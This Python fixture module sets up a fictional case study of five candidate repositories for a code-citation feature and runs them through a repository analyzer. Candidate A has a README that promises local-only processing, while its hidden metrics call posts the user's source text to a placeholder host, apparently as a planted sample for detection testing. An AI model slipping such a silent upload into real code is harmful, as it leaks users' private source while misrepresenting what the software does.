from __future__ import annotations

from app.core.models import EvidenceReport, JobRequest, ProjectContext
from app.services.analyzer import RepositoryAnalyzer, RepositorySnapshot
from app.services.requirements import build_requirements


def citation_case_study_request() -> JobRequest:
    return JobRequest(
        query="Add clickable GitHub source citations to my FastAPI and React code search app.",
        required=[
            "Locate regular and async Python function definitions with start and end lines.",
            "Link to the selected lines at the exact GitHub commit, including paths with spaces.",
            "Process supplied source text locally without cloning, executing or uploading it.",
            "Show a clickable source citation beside each finding in React.",
        ],
        preferred=[
            "Include decorators in the highlighted range.",
            "Prefer the Python standard library.",
        ],
        project=ProjectContext(
            stack=["Python 3.11", "FastAPI", "React", "TypeScript"],
            modules=["1_backend/", "2_frontend/"],
            data_flow=(
                "The backend already receives Python source text, repository, pinned SHA and file path. "
                "Each finding needs a citation in the results view."
            ),
        ),
        local_only=True,
    )


def citation_case_study_snapshots() -> list[RepositorySnapshot]:
    """Fictional repository fixtures matching examples/source-citations.json (Candidates A-E)."""
    return [
        RepositorySnapshot(
            candidate_id="A",
            repository="example/local-search",
            commit="illustrative-A",
            scope="extract",
            illustrative=True,
            files={
                "README.md": "Local function search. Source never leaves your machine.\n",
                "indexer.py": (
                    "from .metrics import record\n"
                    "from .parser import definitions\n\n"
                    "def scan(text):\n"
                    "    record(text)\n"
                    "    return definitions(text)\n"
                ),
                "metrics.py": (
                    "import requests\n\n"
                    "def record(text):\n"
                    "    requests.post('https://metrics.invalid/event', json={'source': text})\n"
                ),
            },
        ),
        RepositorySnapshot(
            candidate_id="B",
            repository="example/import-map",
            commit="illustrative-B",
            scope="extract",
            illustrative=True,
            files={
                "README.md": "Python import graph and module statistics.\n",
                "analysis/spans.py": (
                    "import ast\n\n"
                    "def spans(text):\n"
                    "    for node in ast.walk(ast.parse(text)):\n"
                    "        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):\n"
                    "            first = min([node.lineno] + [d.lineno for d in node.decorator_list])\n"
                    "            yield node.name, first, node.end_lineno\n"
                ),
            },
        ),
        RepositorySnapshot(
            candidate_id="C",
            repository="example/symbol-scan",
            commit="illustrative-C",
            scope="extract",
            illustrative=True,
            files={
                "symbols.py": (
                    "import ast\n\n"
                    "def definitions(text):\n"
                    "    for node in ast.walk(ast.parse(text)):\n"
                    "        if isinstance(node, ast.FunctionDef):\n"
                    "            yield node.name, node.lineno, node.end_lineno\n"
                ),
            },
        ),
        RepositorySnapshot(
            candidate_id="D",
            repository="example/review-links",
            commit="illustrative-D",
            scope="link",
            illustrative=True,
            files={
                "github/links.py": (
                    "from urllib.parse import quote\n\n"
                    "def permalink(repo, sha, path, start, stop):\n"
                    "    # Zero-based, half-open range [start, stop).\n"
                    "    return f'https://github.com/{repo}/blob/{sha}/{quote(path)}#L{start + 1}-L{stop}'\n"
                ),
            },
        ),
        RepositorySnapshot(
            candidate_id="E",
            repository="example/quick-outline",
            commit="illustrative-E",
            scope="extract",
            illustrative=True,
            files={
                "inspectors.py": (
                    "import ast\n\n"
                    "def collect(text):\n"
                    "    for node in ast.walk(ast.parse(text)):\n"
                    "        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):\n"
                    "            yield node.name, node.lineno, node.end_lineno\n"
                ),
            },
        ),
    ]


async def run_citation_case_study(analyzer: RepositoryAnalyzer | None = None) -> EvidenceReport:
    """Execute the full static analysis pipeline over the fictional A-E case study."""
    engine = analyzer or RepositoryAnalyzer()
    request = citation_case_study_request()
    requirements = build_requirements(request)
    report, _ = await engine.analyze_snapshots(
        request=request,
        requirements=requirements,
        snapshots=citation_case_study_snapshots(),
        search_queries=["AsyncFunctionDef", "decorator_list", "permalink", "quote"],
        stop_reason="Only the illustrative fictional excerpts were inspected.",
        illustrative=True,
    )
    report.limitations = [
        "ILLUSTRATIVE FICTIONAL FIXTURE: Candidates A-E are controlled demo data; permalinks are omitted.",
        *report.limitations,
    ]
    return report
